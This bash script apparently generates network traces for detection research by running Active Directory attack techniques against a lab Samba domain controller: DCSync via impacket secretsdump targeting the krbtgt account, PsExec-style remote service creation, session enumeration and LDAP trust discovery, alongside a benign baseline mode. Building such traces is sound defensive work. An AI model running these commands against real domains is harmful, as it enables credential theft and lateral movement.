#!/bin/bash
# Domain client driver. One MODE = one trace. Best-effort: against a Samba DC some requests
# (SVCCTL CreateService, Terminal-Services enum) are refused; the CLIENT REQUEST on the wire is
# the detection marker, so we log the server's reply and still exit 0. An unknown MODE exits 2.
HOST="${1:-victim}"; MODE="${2:-dcsync}"
DC_IP=203.0.113.10
DC_HOST=dc.lab.test
REALM=LAB.TEST
ADMIN='Administrator'
PASS='Passw0rd!Lab123'
BASE='DC=lab,DC=test'
grep -q "$DC_HOST" /etc/hosts || echo "$DC_IP $DC_HOST dc" >> /etc/hosts

imp(){ n="$1"; shift; if command -v "impacket-$n" >/dev/null 2>&1; then "impacket-$n" "$@"; elif command -v "$n.py" >/dev/null 2>&1; then "$n.py" "$@"; else echo "UNAVAILABLE impacket-$n"; return 127; fi; }

echo "[gen] waiting for DC $DC_IP (LDAP 389 + SMB 445)"
for i in $(seq 1 90); do
  if timeout 2 bash -c ": </dev/tcp/$DC_IP/445" 2>/dev/null && timeout 2 bash -c ": </dev/tcp/$DC_IP/389" 2>/dev/null; then echo "[gen] DC reachable after ${i}s"; break; fi
  sleep 2
done
sleep 3   # let tcpdump settle and samba finish opening all services

run(){ echo "+ $*"; "$@" 2>&1 | sed 's/^/  /'; echo "  (rc=${PIPESTATUS[0]})"; }

case "$MODE" in
  dcsync)
    echo "### DCSync: DRSUAPI DsGetNCChanges -just-dc-user krbtgt (default RPC packet privacy / sealed)"
    run imp secretsdump -just-dc-user krbtgt "$REALM/$ADMIN:$PASS@$DC_IP"
    echo "-- direct IDL_DRSGetNCChanges (opnum 3), sealed, so the replication request itself is on the wire:"
    run /opt/venv/bin/python3 /lab/drsuapi_getncchanges.py "$DC_IP" "$REALM" "$ADMIN" "$PASS" privacy
    ;;
  dcsync-nopriv)
    echo "### DCSync variant: DRSUAPI bind + DsGetNCChanges with PKT_INTEGRITY (sign only, no seal), opnum 3 stub cleartext"
    run /opt/venv/bin/python3 /lab/drsuapi_getncchanges.py "$DC_IP" "$REALM" "$ADMIN" "$PASS" integrity
    ;;
  psexec)
    echo "### Remote service create over SVCCTL (pipe svcctl): OpenSCManagerW + CreateServiceW. Samba may refuse; request is the marker."
    run imp services "$REALM/$ADMIN:$PASS@$DC_IP" create -name PSEXESVC -display 'PSEXESVC' -path '%SystemRoot%\PSEXESVC.exe'
    run imp services "$REALM/$ADMIN:$PASS@$DC_IP" create -name LabSvc -display 'Lab Service' -path 'C:\Windows\labsvc.exe'
    run imp services "$REALM/$ADMIN:$PASS@$DC_IP" status -name PSEXESVC
    run imp services "$REALM/$ADMIN:$PASS@$DC_IP" delete -name PSEXESVC
    ;;
  qwinsta)
    echo "### Terminal-Services session enumeration (TSTS): qwinsta / quser. Samba lacks TermSrv; bind/request is the marker."
    run imp tstool "$REALM/$ADMIN:$PASS@$DC_IP" qwinsta
    ;;
  trust-discovery)
    echo "### Domain trust discovery via LDAP (objectClass=trustedDomain)"
    echo "-- cleartext simple bind (plaintext creds, as dsquery can):"
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -b "CN=System,$BASE" '(objectClass=trustedDomain)' trustPartner trustDirection trustType flatName
    echo "-- SASL GSSAPI sign+seal (dsquery default; filter encrypted on the wire):"
    echo "$PASS" | kinit "$ADMIN@$REALM" 2>&1 | sed 's/^/  /' || true
    run ldapsearch -Y GSSAPI -H "ldap://$DC_HOST" -b "CN=System,$BASE" '(objectClass=trustedDomain)' trustPartner
    echo "-- impacket GetADUsers (LDAP) for contrast:"
    run imp GetADUsers -all "$REALM/$ADMIN:$PASS" -dc-ip "$DC_IP"
    ;;
  share-removal)
    echo "### SMB tree connect to a share then disconnect (net use /delete equivalent)"
    run smbclient "//$DC_IP/netlogon" -U "$REALM\\$ADMIN%$PASS" -c 'ls; quit'
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'ls; quit'
    ;;
  benign)
    echo "### Benign domain activity: Kerberos logon, SMB listing + file read/write, LDAP user lookup, samba-tool query"
    echo "$PASS" | kinit "$ADMIN@$REALM" 2>&1 | sed 's/^/  /' || true
    run klist
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'ls'
    printf 'hello lab %s\n' "$(date)" > /tmp/hello.txt
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'cd lab.test; put /tmp/hello.txt hello.txt; get hello.txt /tmp/back.txt; ls'
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -b "CN=Users,$BASE" '(sAMAccountName=labuser)' cn sAMAccountName userPrincipalName
    samba-tool user list -U "$ADMIN%$PASS" -H "ldap://$DC_IP" 2>&1 | sed 's/^/  /' || samba-tool domain info "$DC_IP" 2>&1 | sed 's/^/  /' || true
    ;;
  *) echo "Error: mode '$MODE' has no branch. Add one for the new trace." >&2; exit 2;;
esac
echo "[gen] mode $MODE complete"
exit 0
